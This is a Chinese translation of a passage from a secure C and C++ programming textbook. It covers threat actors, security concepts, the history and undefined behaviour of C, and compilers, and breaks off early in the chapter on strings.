内部人员威胁来自组织的现任或前任员工或承包商，他们对已被攻破的信息系统、网络或数据拥有合法访问权限 [Andersen 2004]。由于内部人员对其组织的网络和系统拥有合法访问权限，他们无需技术精湛即可实施攻击。技术娴熟的内部人员会增加威胁，他们可以发起影响立即且广泛的攻击。这些技术内部人员可能还知道如何掩盖痕迹，使发现其身份更加困难。内部人员可能出于各种因素而行动。财务收益是某些行业的常见动机，报复可能跨越行业。出于财务收益或为了在新雇主面前提升声誉，窃取知识产权很普遍。自 2001 年以来，CERT 内部人员威胁中心已收集和分析了 700 多起内部人员网络犯罪的信息，范围从国家安全间谍活动到商业秘密窃取 [Cappelli 2012]。

### 罪犯

罪犯是希望从其活动中获利的个人或有组织犯罪集团成员。常见犯罪包括拍卖欺诈和身份盗窃。使用伪造电子邮件和欺诈性网站的钓鱼攻击旨在诱骗收件人泄露个人财务数据，如信用卡号、账户用户名和密码以及社会安全号码，此类攻击在数量和复杂性上都有所增加。网络罪犯还可能试图入侵系统以获取信用卡信息（从中可直接获利）或可出售或用于敲诈勒索的敏感信息。

### 竞争情报专业人员

企业间谍自称竞争情报专业人员，甚至有自己的专业协会。竞争情报专业人员可能从目标组织内部工作，通过受雇来窃取和销售商业秘密或进行其他形式的企业间谍活动。其他人可能通过互联网、拨号线路、物理入侵或与另一家公司网络相连的合作伙伴（供应商、客户或经销商）网络获得访问权限。自冷战结束以来，许多国家一直在利用其情报收集能力从大型公司获取专有信息。

8. 参见 www.scip.org。

### 恐怖分子

网络恐怖主义是针对计算机、网络和其他信息系统的非法攻击或攻击威胁，旨在恐吓或胁迫政府或其人民以推进政治或社会目标 [Denning 2000]。由于恐怖分子的目标与（例如）罪犯不同，他们可能实施的攻击也不同。例如，恐怖分子可能有兴趣攻击关键基础设施，如监控控制和数据采集（SCADA）系统，该系统控制提供电力或燃气等基本服务的设备。虽然这是一个令人担忧的问题，但这些系统比典型的企业信息系统要难攻击得多。出于政治动机的网络攻击作为一种抗议形式，通常涉及网站篡改（带有政治信息）或某种类型的 DoS 攻击，并且通常由松散组织的黑客组织（如 Anonymous）或具有黑客技能、同情某个特定事业或在冲突中站在某一方的个人实施 [Kerr 2004]。

### 信息战人员

根据战略与国际研究中心（CSIS）的说法，美国面临着来自外国情报机构和军队在网络空间的“长期挑战”。国防部、商务部、国土安全部及其他政府机构已报告未知外国实体的入侵 [CSIS 2008]。CSIS 维护着一个重大网络事件列表，用于跟踪国际上报告的攻击。例如，NASA 监察长报告称，2011 年有 13 次 APT（高级持续性威胁）攻击成功攻破了 NASA 计算机。在一次攻击中，入侵者窃取了 150 名用户的凭据，这些凭据可用于未经授权访问 NASA 系统。而且，在 2011 年 12 月，据报道，美国商会的计算机网络已被与解放军有联系的黑客完全渗透超过一年。黑客可以访问商会计算机中的一切内容，包括成员公司通信以及行业对美国贸易政策的立场。信息战人员已成功访问关键军事技术和宝贵知识产权，他们对美国经济和国家安全构成严重且持续的威胁。

9. 参见 http://csis.org/publication/cyber-events-2006。

## 软件安全

CERT/CC 监控公开的漏洞信息来源，并定期接收漏洞报告。漏洞信息以 CERT 漏洞通告和 US-CERT 漏洞通告的形式发布。CERT/CC 不再是漏洞报告的唯一来源；包括赛门铁克和 MITRE 在内的许多其他组织也报告漏洞数据。

10. 参见 www.kb.cert.org/vuls。

目前，漏洞的最佳来源之一是美国国家标准与技术研究院（NIST）的国家漏洞数据库（NVD）。NVD 从多个来源（包括 CERT/CC）汇总漏洞信息，因此包含来自其各种信息源的漏洞超集。

图 1.3 显示了 2004 年至 2012 年第三季度 NVD 中编目的漏洞数量。第一


本书该版本图表列出了从1995年到2004年向CERT/CC报告的漏洞。不幸的是，这些数字只增未减。

![](img/306ff08bf9633cc820247ee762b7c9da_24_0.png)

图 1.3. NVD中收录的漏洞

CERT首席科学家Gregory E. Shannon博士在向国土安全委员会作证时，对软件安全环境进行了如下描述[Shannon 2011]：

当今的运营网络环境复杂且动态。用户需求和环境因素不断变化，导致了未预料的使用、重新配置以及实践和技术的持续演进。这些环境中的新缺陷和漏洞不断被发现，利用这些环境的手段也在不断增加。仅上个月，CERT协调中心就记录了约250,000个恶意工件实例。在这种环境下，公共和私营机构每天都要应对反复的攻击，以及更严重的前所未有的故障（但不一定是意外的）；两者都需要快速、有能力且敏捷的响应。

由于威胁的数量和复杂性增长速度快于我们开发和部署更安全系统的能力，未来攻击的风险相当大且在增加。

### 1.2. 安全概念

计算机安全防止攻击者通过未经授权的访问或未经授权的使用计算机和网络来实现目标[Howard 1997]。安全包含开发和运营两个要素。开发安全代码需要安全的设计和无缺陷的实现。运营安全需要保护已部署的系统和网络免受攻击。先有鸡还是先有蛋的问题；两者都是实际必需。即使可以开发出完全安全的软件，它仍然需要以安全的方式进行部署和配置。例如，即使是设计得最安全的保险库，如果门没关，也容易受到攻击。最终用户要求软件易于使用、配置和维护，同时保持低廉，这使得情况更加恶化。

图 1.4 显示了这些安全概念之间的关系。

![](img/306ff08bf9633cc820247ee762b7c9da_25_0.png)

图 1.4. 安全概念、参与者和关系

程序由软件组件和自定义开发的源代码构成。软件组件是构成更大型软件程序的元素[Wallnau 2002]。软件组件包括共享库，例如动态链接库 (DLLs)、ActiveX 控件、Enterprise JavaBeans 和其他组合单元。软件组件可以链接到程序中，或在运行时动态绑定。然而，软件组件不会被最终用户直接执行，除非作为更大程序的一部分。因此，软件组件不可能存在漏洞，因为它们在程序上下文之外不可执行。源代码包含原始形式的程序指令。source 一词将代码与代码可能具有的各种其他形式区分开来（例如，目标代码和可执行代码）。虽然有时有必要或希望分析这些非源代码形式（例如，在集成第三方组件且源代码不可用时），但我们专注于源代码，因为本书的主要读者是软件开发人员（他们通常可以访问源代码）。

图 1.4 还显示了参与者和工件之间的关系。这些角色在不同组织中有所不同，但本书使用以下定义：

- 程序员关注源代码的属性，例如正确性、性能和安全性。
- 系统集成商负责集成新的和现有的软件组件，以创建满足特定客户要求的程序或系统。
- 系统管理员负责管理和保护一个或多个系统，包括安装和删除软件、安装补丁以及管理系统权限。
- 网络管理员负责管理网络的安全运行。
- 安全分析师关注安全缺陷的属性以及如何识别它们。
- 漏洞分析师关注分析现有和已部署程序中的漏洞。
- 安全研究人员开发缓解策略和解决方案，可能受雇于工业界、学术界或政府。
- 攻击者是利用漏洞实现目标的恶意行为者。这些目标因威胁而异。攻击者也可以被称为对手、恶意用户、黑客或其他别名。

## 安全策略

安全策略是系统和网络管理员通常应用于其系统的一套规则和实践，以保护系统免受威胁。以下定义摘自 RFC 2828《互联网安全术语表》[Internet Society 2000]：

> **安全策略**
> 
> 一套规则和实践，用于指定或规范系统或组织如何提供安全服务以保护敏感和关键的系统资源。

安全策略可以是隐式的，也可以是显式的。有文档记录、广为人知且可见执行的安全策略有助于建立预期的用户行为。但是，缺乏显式安全策略并不意味着组织免受攻击，因为它没有可违反的安全策略。

## 安全缺陷

软件工程长期以来一直关注消除*软件缺陷*。软件缺陷是将人为错误编码到软件中的过程，包括遗漏。软件缺陷可能在软件开发生命周期的任何阶段产生。例如，已部署产品中的缺陷可能源于表述错误或误述的需求。

**安全缺陷**
构成潜在安全风险的软件缺陷。

并非所有软件缺陷都构成安全风险。那些构成安全风险的缺陷是*安全缺陷*。如果我们接受安全缺陷是一种软件缺陷，那么我们也必须接受，通过消除所有软件缺陷，我们可以消除所有安全缺陷。这一前提构成了软件工程与安全编程之间关系的基础。质量的提高（例如按每千行代码的缺陷数衡量）很可能也会带来安全性的提高。因此，许多旨在消除软件缺陷的工具、技术和流程也可以用于消除安全缺陷。

然而，许多安全缺陷未被发现，因为传统的软件开发流程很少假设攻击者的存在。例如，测试通常会验证应用程序对合理范围的用户输入表现正确。不幸的是，攻击者很少合乎常理，他们会花费大量时间设计能够破坏系统的输入。为了根据安全缺陷所带来的风险来*识别*和*优先处理*它们，现有的工具和方法必须扩展或补充，以假设攻击者的存在。

## 漏洞

并非所有安全缺陷都会导致漏洞。但是，当程序的输入数据（例如命令行参数）在传输到程序的过程中跨越安全边界时，安全缺陷可能导致程序易受攻击。这种情况可能发生在：包含安全缺陷的程序被安装了比运行程序的人员更高的执行权限，或者该程序被网络服务使用，其输入数据通过网络连接到达。

**漏洞**
允许攻击者违反显式或隐式安全策略的一组条件。

同一定义也用于ISO/IEC TS 17961 *C安全编码规则*技术规范草案[Seacord 2012a]。安全缺陷也可以在不具备创建漏洞所需所有前提条件的情况下存在。例如，程序可能包含一个缺陷，允许用户运行继承该程序权限的任意代码。如果程序没有特殊权限且只能由本地用户访问，则这不是漏洞，因为不可能违反安全策略。但是，这个缺陷仍然是一个安全缺陷，因为该程序可能会在可能发生特权提升的系统中重新部署或重复使用，从而允许攻击者以提升的权限执行代码。

漏洞可以在没有安全缺陷的情况下存在。因为安全是一种质量属性，必须与其他质量属性（如性能和可用性）进行权衡[Bass 2013]，软件设计师可能会*有意选择*让其产品易受某种形式的利用。故意决定不消除漏洞并不意味着软件是安全的，而只是意味着软件设计师代表软件消费者接受了风险。

图 1.4 显示程序可能包含漏洞，而计算机系统和网络可能*拥有*漏洞。这一区别可能被视为微不足道，但程序在实际部署到计算机系统或网络之前并不真正易受攻击。如果程序没有安装——并且没有以攻击者可以利用它来违反*安全策略*的方式安装，那么没有人可以使用你办公室磁盘上的程序来攻击你。此外，现实世界中的漏洞通常由该软件的特定配置决定，该配置使得固有的安全缺陷可以被利用。由于这一区别有些难以传达，我们经常在本书以及CERT/CC漏洞通告和警告中讨论程序*包含漏洞*或*易受攻击*。

## 漏洞利用

软件中的漏洞易受利用。漏洞利用可以采取多种形式，包括蠕虫、病毒和特洛伊木马。

**漏洞利用**


一种利用安全漏洞违反显式或隐式安全策略的技术。

漏洞利用的存在让安全分析师感到不安。因此，人们对漏洞利用代码的目的做出了细微的区分。例如，概念验证漏洞利用是为证明漏洞的存在而开发的。概念验证漏洞利用可能是必要的，例如，当供应商因负面宣传或提供补丁的成本而不愿承认漏洞存在时。漏洞也可能很复杂，通常需要概念验证漏洞利用来向供应商证明漏洞确实存在。

当得到妥善管理时，概念验证漏洞利用是有益的。然而，很明显，落入不法分子手中的概念验证漏洞利用可以迅速转变为蠕虫或病毒，或用于发动攻击。

安全研究人员喜欢区分不同类型的漏洞利用，但当然事实是，所有形式的漏洞利用都编码了知识，而知识就是力量。了解程序如何被利用是开发安全软件的宝贵工具。然而，针对已知漏洞传播漏洞利用代码可能对每个人都有害。在编写本书时，我们决定仅为示例程序包含示例漏洞利用。虽然这些信息可用于多种目的，但创建实际漏洞利用仍然需要大量的知识和专业知识。

## 缓解措施

缓解措施是针对软件缺陷的*解决方案*，或是可应用于防止漏洞被利用的变通方法。[1] 在源代码级别，缓解措施可以简单到将无界字符串复制操作替换为有界操作。在系统或网络级别，缓解措施可能涉及关闭端口或过滤流量，以防止攻击者访问漏洞。

[1]. 缓解措施也被称为*对策*或*避免策略*。

消除安全缺陷的首选方法是查找并修正实际缺陷。然而，在某些情况下，通过防止恶意输入到达缺陷来消除安全缺陷可能更具成本效益。通常，这种方法不太可取，因为它要求开发人员了解并保护代码免受各种攻击，以及识别和保护代码中导致缺陷的所有路径。

**缓解措施**
可防止或限制针对漏洞的利用的方法、技术、流程、工具或运行时库。

漏洞还可以通过隔离漏洞或防止恶意输入到达易受攻击的代码来在运营层面*解决*。当然，在运营层面解决漏洞会显著增加缓解措施的成本，因为成本从开发人员转移到了系统管理员和最终用户。此外，由于缓解措施必须由主机系统管理员或用户成功实施，因此存在漏洞无法在所有情况下都得到妥善解决的风险增加。

### 1.3. C 和 C++

编写关于C和C++安全编程的书籍的决定基于这些语言的流行度、庞大的遗留代码库以及在这些语言中开发的新代码量。TIOBE指数是衡量编程语言流行度的一种指标。表1.2显示了2013年1月的TIOBE指数，表1.3显示了语言流行度的长期趋势。

表 1.2. TIOBE 指数（2013年1月）

| 2013年1月排名 | 2012年1月排名 | 编程语言 | 2013年1月评级 | 2012年1月变化 | 状态 |
|---|---|---|---|---|---|
| 1 | 2 | C | 17.855% | +0.89% | A |
| 2 | 1 | Java | 17.417% | -0.05% | A |
| 3 | 5 | Objective-C | 10.283% | +3.37% | A |
| 4 | 4 | C++ | 9.140% | +1.09% | A |
| 5 | 3 | C# | 6.196% | -2.57% | A |
| 6 | 6 | PHP | 5.546% | -0.16% | A |
| 7 | 7 | (Visual) Basic | 4.749% | +0.23% | A |
| 8 | 8 | Python | 4.173% | +0.96% | A |
| 9 | 9 | Perl | 2.264% | -0.50% | A |
| 10 | 10 | JavaScript | 1.976% | -0.34% | A |
| 11 | 12 | Ruby | 1.775% | +0.34% | A |
| 12 | 24 | Visual Basic .NET | 1.043% | +0.56% | A |
| 13 | 13 | Lisp | 0.953% | -0.16% | A |
| 14 | 14 | Pascal | 0.932% | +0.14% | A |
| 15 | 11 | Delphi/Object Pascal | 0.919% | -0.65% | A |
| 16 | 17 | Ada | 0.651% | +0.02% | B |
| 17 | 23 | MATLAB | 0.641% | +0.13% | B |
| 18 | 20 | Lua | 0.633% | +0.07% | B |
| 19 | 21 | Assembly | 0.629% | +0.08% | B |
| 20 | 72 | Bash | 0.613% | +0.49% | B |

表 1.3. TIOBE 长期历史（2013年1月）

| 编程语言 | 2013年1月排名 | 2008年1月排名 | 1998年1月排名 | 1988年1月排名 |
|---|---|---|---|---|
| C | 1 | 2 | 1 | 1 |
| Java | 2 | 1 | 4 | — |
| Objective-C | 3 | 45 | — | — |
| C++ | 4 | 5 | 2 | 7 |
| C# | 5 | 8 | — | — |
| PHP | 6 | 4 | — | - |
| (Visual) Basic | 7 | 3 | 3 | 5 |
| Python | 8 | 6 | 30 | — |
| Perl | 9 | 7 | 17 | — |
| JavaScript | 10 | 10 | 26 | — |
| Lisp | 13 | 19 | 6 | 2 |
| Ada | 16 | 22 | 12 | 3 |

此外，报告给CERT/CC的绝大多数漏洞都发生在用C或C++编写的程序中。在探讨原因之前，我们简要回顾一下这些语言的历史。

### 简史

Dennis Ritchie在第二次编程语言历史会议上发表了《C语言的发展》[Bergin 1996]。C语言在20世纪70年代初被创建，作为UNIX操作系统的系统实现语言。C源自无类型语言B [Johnson 1973]，而B又源自基本组合编程语言（BCPL）[Richards 1979]。BCPL由Martin Richards在20世纪60年代设计，并在20世纪70年代初用于多个项目。B可以被视为没有类型的C，或者更准确地说，是BCPL被精炼并压缩到8K字节内存中的结果。

《C程序设计语言》，通常称为“K&R”[Kernighan 1978]，最初出版于1978年。这一时期的语言变化主要集中在可移植性上，这是由于将代码移植到Interdata 8/32计算机所致。当时，C语言仍显示出其无类型起源的强烈迹象。

ANSI在1983年夏季成立了X3J11委员会。ANSI的目标是“为C编程语言制定一个清晰、一致且明确的标准，该标准编纂了C的通用现有定义，并促进用户程序在C语言环境中的可移植性”[ANSI 1989]。X3J11于1989年底发布了报告，该标准随后被国际标准化组织（ISO）接受为ISO/IEC 9899-1990。这些出版物之间没有技术差异，尽管ANSI标准的章节被重新编号并成为ISO标准中的条款。该标准的两种形式通常称为C89，或偶尔称为C90（来自批准日期）。该标准的第一版随后由ISO/IEC 9899/COR1:1994、ISO/IEC 9899/AMD1:1995和ISO/IEC 9899/COR2:1996进行修订和更正。ISO/IEC 9899/AMD1:1995修订通常称为AMD1；修订后的标准有时称为C95。

该标准的第一版（及修订版）随后被ISO/IEC 9899:1999 [ISO/IEC 1999]取代。C标准的这个版本通常称为C99。更近期地，该标准的第二版被ISO/IEC 9899:2011 [ISO/IEC 2011]取代，通常称为C11。

C语言的直接后代包括并发C [Gehani 1989]、Objective-C [Cox 1991]、C* [Thinking 1990]和尤其是C++ [Stroustrup 1986]。C语言也广泛用作各种编译器的中间表示（作为可移植汇编语言），既用于像C++这样的直接后代，也用于像Modula 3 [Nelson 1991]和Eiffel [Meyer 1988]这样的独立语言。

在C的这些后代中，C++被广泛采用。C++由Bjarne Stroustrup在1983-85年期间在贝尔实验室编写。在1983年之前，Stroustrup向C添加了功能并形成了他所谓的“带类的C”。C++一词首次使用是在1983年。

C++在其首次发布后得到了显著发展。特别是，《带注释的C++参考手册》（ARM C++）[Ellis 1990]添加了异常和模板，而ISO C++添加了运行时类型识别（RTTI）、命名空间和标准库。C++标准的最新版本是ISO/IEC 14882:2011，通常称为C++11 [ISO/IEC 14882:2011]。

C和C++语言至今仍在不断发展。C标准由编程语言C的国际标准化工作组（ISO/IEC JTC1 SC22 WG14）维护。美国立场由INCITS PL22.11 C技术委员会代表。C++标准由编程语言C++的国际标准化工作组（ISO/IEC JTC1 SC22 WG21）维护。美国立场由INCITS PL22.16 C++技术委员会代表。

### C语言有什么问题？

C是一种灵活的高级语言，已被广泛使用超过40年，但却是安全社区的噩梦。C的哪些特性使其容易出现导致安全缺陷的编程错误？

C编程语言旨在成为一种轻量级、占用空间小的语言。当程序员未能实现所需逻辑，因为他们假设C会处理（但实际上不会）时，C的这一特性会导致漏洞。当程序员熟悉表面上相似的语言（如Java、Pascal或Ada）时，这一问题会被放大，这使他们相信C保护程序员的程度比实际情况更好。这些错误的假设导致程序员无法防止越界写入数组、无法捕获整数溢出和截断，以及使用错误数量的参数调用函数。

C语言标准化的原始章程包含若干指导原则。其中，第6点最能深入揭示该语言安全问题的根源：

第6点：保持C的精神。C精神的一些方面可以概括为诸如



- (a) 信任程序员。
- (b) 不要阻止程序员做必要的事。
- (c) 保持语言小巧简单。
- (d) 只提供一种执行操作的方式。
- (e) 让它运行快速，即使不能保证可移植性。

谚语 (a) 和 (b) 与安全和安全直接相悖。在2007年春季伦敦的 WG14 会议上（讨论了 C11 章程），有人提出应将 (a) 修改为“信任并验证。” WG14 认为 (b) 对 C 语言的持续成功至关重要。

C 标准 [ISO/IEC 2011] 定义了几种行为：

区域设置特定行为：行为取决于每个实现所记录的国籍、文化和语言的本地惯例。区域设置特定行为的一个示例是 islower() 函数是否对 26 个小写拉丁字母以外的字符返回 true。

未指定行为：使用未指定的值，或其他 C 标准提供两种或多种可能性且未对任何实例中选择哪一种提出进一步要求的行为。未指定行为的一个示例是函数参数求值的顺序。

实现定义行为：每个实现都记录如何做出选择的未指定行为。实现定义行为的一个示例是有符号整数右移时高阶位的传播。

未定义行为：使用不可移植或错误的程序结构或错误数据时，此国际标准未对其提出任何要求的行为。

附录 J，“可移植性问题”，枚举了 C 语言中这些行为的具体示例。

实现是一组特定的软件，在特定的翻译环境和特定的控制选项下运行，用于执行程序的翻译并支持特定执行环境中函数的执行。实现基本上等同于编译器命令行，包括所选的标志或选项。更改任何标志或选项都可能生成显著不同的可执行文件，因此被视为单独的实现。

C 标准还说明了如何识别未定义行为：

如果约束之外的“应”或“不应”要求被违反，则行为未定义。未定义行为在本国际标准中还通过“未定义行为”一词或省略任何显式行为定义来指示。这三者在强调程度上没有区别；它们都描述“未定义的行为”。

C 标准委员会可出于以下原因将行为归类为未定义：

- 为实现者提供不诊断某些难以诊断的程序错误的许可
- 避免定义会偏向某一种实现策略的晦涩边界情况
- 识别可能的符合语言扩展领域：实现者可以通过为官方未定义行为提供定义来扩展语言

符合要求的实现可以以多种方式处理未定义行为，例如完全忽略该情况并产生不可预测的结果；以环境特有的记录方式翻译或执行程序（可发出诊断消息，也可不发出）；或终止翻译或执行（发出诊断消息）。

未定义行为极其危险，因为编译器不需要对其进行诊断，并且生成的程序中可能出现任何行为。本书中描述的大多数安全漏洞都是利用代码中的未定义行为造成的。

未定义行为的另一个问题是编译器优化。由于编译器无需为未定义行为生成代码，这些行为是优化的候选项。通过假设未定义行为不会发生，编译器可以生成性能更好的代码。

越来越多的编译器编写者利用 C 编程语言中的未定义行为来改进优化。这些优化经常干扰开发人员对其源代码进行因果分析的能力，即分析下游结果对先前结果的依赖性。因此，这些优化消除了软件中的因果性，并增加了软件故障、缺陷和漏洞的概率。

正如附录 J 的标题所示，未指定行为、未定义行为、实现定义行为和区域设置特定行为都是可移植性问题。未定义行为最为棘手，因为其行为在一个编译器版本中可能定义良好，而在后续版本中可能完全改变。C 标准要求实现记录并定义所有实现定义特性和区域设置特定特性以及所有扩展。

从该语言的历史可以看出，可移植性在 C 编程语言诞生之初并非主要目标，但随着语言被移植到不同平台并最终标准化，它逐渐变得重要。当前 C 标准确定了两个级别的可移植程序：符合要求和严格符合要求。

严格符合要求的程序仅使用 C 标准指定的语言和库功能。严格符合要求的程序可以使用条件功能，前提是使用受适当的条件包含预处理指令保护。它不能生成依赖于任何未指定、未定义或实现定义行为的输出，并且不能超过任何最小实现限制。符合要求的程序是符合要求的实现可接受的程序。严格符合要求的程序旨在在符合要求的实现之间实现最大可移植性。符合要求的程序可能依赖于符合要求的实现的不可移植功能。

可移植性要求逻辑在与底层机器架构无关的抽象级别进行编码，并转换或编译为底层表示。问题源于对这些抽象的语义及其如何转换为机器级指令的不精确理解。这种理解不足导致假设不匹配。

C 编程语言缺乏类型安全。类型安全由两个属性组成：保持性和进展性 [Pfenning 2004]。保持性规定，如果变量 x 具有类型 t，并且 x 求值为值 v，那么 v 也具有类型 t。进展性告诉我们，表达式求值不会以任何意外方式卡住：要么我们有一个值（并完成），要么有继续的方法。一般来说，类型安全意味着对特定类型的任何操作都会产生该类型的另一个值。C 源自两种无类型语言，仍然表现出无类型或弱类型语言的许多特征。例如，可以在 C 中使用显式转换将指向一种类型的指针转换为指向另一种类型的指针。如果对生成的指针进行解引用，结果是未定义的。操作可以合法地对不同长度的有符号和无符号整数使用隐式转换并产生无法表示的结果。这种缺乏类型安全导致了广泛的安全缺陷和漏洞。

出于这些原因，C 程序员有责任开发没有未定义行为的代码，无论是否有编译器的帮助。

总之，C 是一种流行语言，在许多情况下可能是各种应用程序的首选语言，尽管它具有常被滥用的特征，导致安全缺陷。随着语言标准、编译器和工具的发展，这些问题中的一些可以得到解决。短期内，改进的最佳希望在于教育开发人员如何通过识别常见安全缺陷并应用适当的缓解措施来安全地编程。长期内，必须对 C 语言标准进行改进，并在符合要求的编译器和库中实现，以使 C 继续成为开发安全系统的可行语言。

## 旧版代码

在语言标准化之前创建（并传承）了大量旧版 C 代码。例如，Sun 的外部数据表示（XDR）库几乎完全使用 K&R C 实现。由于编译器标准较宽松，旧版 C 代码更容易存在安全缺陷，并且由于由此产生的编码风格，更难以保障安全。

## 其他语言

由于 C 存在这些固有问题，许多安全专业人员建议使用其他语言，例如 Java。尽管 Java 解决了 C 的许多问题，但它仍然容易受到实现级别和设计级别安全缺陷的影响。Java 通过 Java 本机接口 (JNI) 与用其他语言编写的应用程序和库进行交互的能力，允许系统由 Java 和 C 或 C++ 组件组成。

采用 Java 通常不是可行的选择，因为已在 C 源代码、编程专业知识和开发环境方面进行了投资。C 也可能出于性能或其他与安全无关的原因被选用。出于任何原因，当使用 C 和 C++ 开发程序时，生成安全代码的责任在很大程度上落在程序员身上。

使用 C 的另一种替代方案是使用 C 方言，例如 Cyclone [Grossman 2005]。Cyclone 的设计旨在提供 Java 的安全保证（没有有效程序会犯安全违规），同时保持 C 的语法、类型、语义和惯例完整。Cyclone 目前受支持于 32 位 Intel 架构 (IA-32) Linux 和使用 Cygwin 的 Windows 上。12

- 12. Cygwin 是一个类似 Linux 的 Windows 环境。

尽管具有这些特性，但由于该语言相对不受欢迎，导致缺乏工具和程序员，Cyclone 可能不是工业应用的合适选择。

D 是一种通用系统和应用程序编程语言。D 在很大程度上基于 C++ 语言，但删除了



诸如 C 源代码兼容性和与 C++ 的链接兼容性等特性，使 D 能够提供消除或至少减少常见编程错误的语法和语义构造 [Alexandrescu 2010]。

### 1.4. Development Platforms

软件漏洞可以在不同抽象层级上进行审视。在较高抽象层级上，软件漏洞可能在多种语言和多种操作系统环境中普遍存在。本书关注的是在通用 C 和 C++ 编程中容易引入的软件缺陷。漏洞通常涉及与环境的交互，因此在不假设特定操作系统的情况下很难描述。编译、链接和执行的差异可能导致截然不同的利用方式和截然不同的缓解策略。

为了更好地说明漏洞、利用方式和缓解策略，本书聚焦于 Microsoft Windows 和 Linux 操作系统。选择这两个操作系统是因为它们的普及度、在关键基础设施中的广泛应用以及易受攻击的特性。操作系统软件的漏洞已由科罗拉多州立大学的 O. H. Alhazmi 和 Y. K. Malaiya 进行了定量评估 [Alhazmi 2005a]。

### Operating Systems

#### Microsoft Windows

本书中的许多示例均基于 Microsoft Windows 操作系统产品系列，包括 Windows 7、Windows Vista、Windows XP、Windows Server 2003、Windows 2000、Windows Me、Windows 98、Windows 95、Windows NT Workstation、Windows NT Server 及其他产品。

#### Linux

Linux 是由 Linus Torvalds 在全球开发者协助下创建的免费 UNIX 衍生版。Linux 可用于多种不同平台，但通常用于基于 Intel 的机器上。

### Compilers

编译器及其关联运行时的选择对程序安全性有重大影响。本书中的示例主要针对 Windows 上的 Visual C++ 和 Linux 上的 GCC 编写，将在以下章节中描述。

#### Visual C++

Microsoft 的 Visual C++ 是 Windows 平台上占主导地位的 C 和 C++ 编译器。Visual C++ 实际上是 Microsoft 产品系列，包括 Visual Studio 2012、Visual Studio 2010、Visual Studio 2008、Visual Studio 2005 及旧版本。这些版本均广泛使用，功能各异，包括所提供的安全特性。一般来说，较新版本的编译器提供更多且更先进的安全特性。例如，Visual Studio 2012 包含对 C++11 标准的改进支持。

#### GCC

GNU 编译器套件（GCC）包含 C、C++、Objective-C、Fortran、Java 和 Ada 的前端，以及这些语言的库。GCC 编译器是 Linux 平台上占主导地位的 C 和 C++ 编译器。

GCC 支持三个版本的 C 标准：C89、AMD1 和 C99。默认情况下，GCC 编译器遵循 ANSI（ISO C89）标准加上 GNU 扩展。GCC 编译器还支持 -std 标志，允许用户在编译 C 程序时指定语言标准。目前，GCC 编译器不完全支持 ISO C99 规范，多个功能被列为缺失或损坏。13 GCC 还对 C11 标准的部分内容提供有限且不完整的支持。

13. 有关更多信息，请参见 http://gcc.gnu.org/95status.html。

### 1.5. Summary

这并非秘密：常见的日常软件缺陷导致了大多数软件漏洞。这对于 C 和 C++ 尤其如此，因为这些语言的设计假设开发人员具备并非总是存在的专业水平。结果是交付了大量缺陷，其中一些可能导致漏洞。随后，软件开发人员回应用户发现的漏洞（有些出于恶意），接着是修补和安装的循环。然而，补丁数量众多，系统管理员无法跟上安装进度。补丁本身往往包含安全缺陷。应对安全缺陷的策略行不通。需要一种预防和早期移除安全缺陷的策略。

尽管软件安全问题的主要原因是软件缺陷，但有缺陷的软件却很常见。最广泛使用的操作系统每千行代码有一到两个缺陷，包含数百万行代码，因此通常有数千个缺陷 [Davis 2003]。应用软件虽然规模较小，但每千行代码的缺陷数量相似。并非每个缺陷都是安全问题，但如果只有 1% 或 2% 导致安全漏洞，风险也是巨大的。

SANS Institute 研究主管 Alan Paller 表示沮丧地说：“[SANS Institute Top 20 Internet Security] 漏洞列表上的所有内容都是糟糕的编码、测试和松散软件工程的结果。这些并非‘前沿’问题，正如无辜的旁观者可能轻易假设的那样。所有这些都有技术解决方案，但它们只是没有被实施” [Kirwan 2004]。

了解漏洞来源并学习安全编程对于保护互联网和我们自身免受攻击至关重要。减少安全缺陷需要基于合理设计原则和有效质量管理实践的有纪律的工程方法。

### 1.6. Further Reading

AusCERT 对澳大利亚广泛行业（包括公共部门和私营部门组织）的威胁进行调查 [AusCERT 2006]。Bill Fithen 及其同事为软件漏洞提供了更正式的模型 [Fithen 2004]。由美国特勤局和 CERT/CC 进行的 Insider Threat Study 报告 [Randazzo 2004]，通过分析威胁的行为和技术两个方面，对内部人员行为进行了全面分析。

Bruce Schneier 在其著作 Secrets and Lies [Schneier 2004] 中进一步阐述了本书中有时范围较窄的软件安全主题的背景。

本书不详细介绍运营安全，但这是 The CERT Guide to System and Network Security Practices [Allen 2001] 的主题。软件开发与运营安全的交叉领域最好由 Mark G. Graff 和 Kenneth R. van Wyk 在 Secure Coding: Principles & Practices [Graff 2003] 中介绍。

## Chapter 2. Strings

与 Dan Plakosh、Jason Rafail 和 Martin Sebor 合著

- Daniel Plakosh 是卡内基梅隆大学软件工程学院（SEI）CERT 计划的高级技术人员。Jason Rafail 是 Impact Consulting Solutions 的高级网络安全顾问。Martin Sebor 是思科系统公司的技术负责人。

> 但邪恶之物，身披悲伤长袍，袭击了君主的高位。
> —埃德加·爱伦·坡，《厄舍府的倒塌》

### 2.1. Character Strings

来自命令行参数、环境变量、控制台输入、文本文件和网络连接等来源的字符串在安全编程中备受关注，因为它们为外部输入影响程序行为和输出提供了途径。例如，图形和 Web 应用程序大量使用文本输入字段，而且由于 XML 等标准，程序间交换的数据也越来越以字符串形式存在。因此，字符串表示、字符串管理和字符串操作中的弱点导致了广泛的软件漏洞和利用方式。

字符串是软件工程中的基本概念，但在 C 或 C++ 中不是内置类型。标准 C 库支持类型 `char` 的字符串和类型 `wchar_t` 的宽字符串。

### String Data Type

字符串由一个连续的字符序列组成，以第一个空字符终止并包含该空字符。指向字符串的指针指向其首字符。字符串的长度是空字符之前的字节数，字符串的值是包含字符的值按顺序组成的序列。图 2.1 显示了“hello”的字符串表示。

![](img/306ff08bf9633cc820247ee762b7c9da_34_0.png)

字符串作为字符数组实现，容易受到与数组相同的问题的影响。

因此，数组的安全编码实践也应应用于以空字符结尾的字符串；请参阅 _CERT C 安全编码标准_ [Seacord 2008] 中的“数组（ARR）”章节。在处理字符数组时，定义一些术语很有用：

- **Bound**：数组中的元素数量。
- **Lo**：数组第一个元素的地址。
- **Hi**：数组最后一个元素的地址。
- **TooFar**：数组中多出一个元素的地址，即 Hi 元素之后的元素。
- **Target size (Tsize)**：与 `sizeof(array)` 相同。

C 标准允许创建指向数组对象最后一个元素之后一个位置的指针，尽管这些



指针在未引发未定义行为的情况下不能被解引用。在处理字符串时，一些额外的术语也很有用：

## 以空字符结尾

在结尾处或之前，存在空终止符。

## 长度

空终止符之前的字符数。

## 数组大小

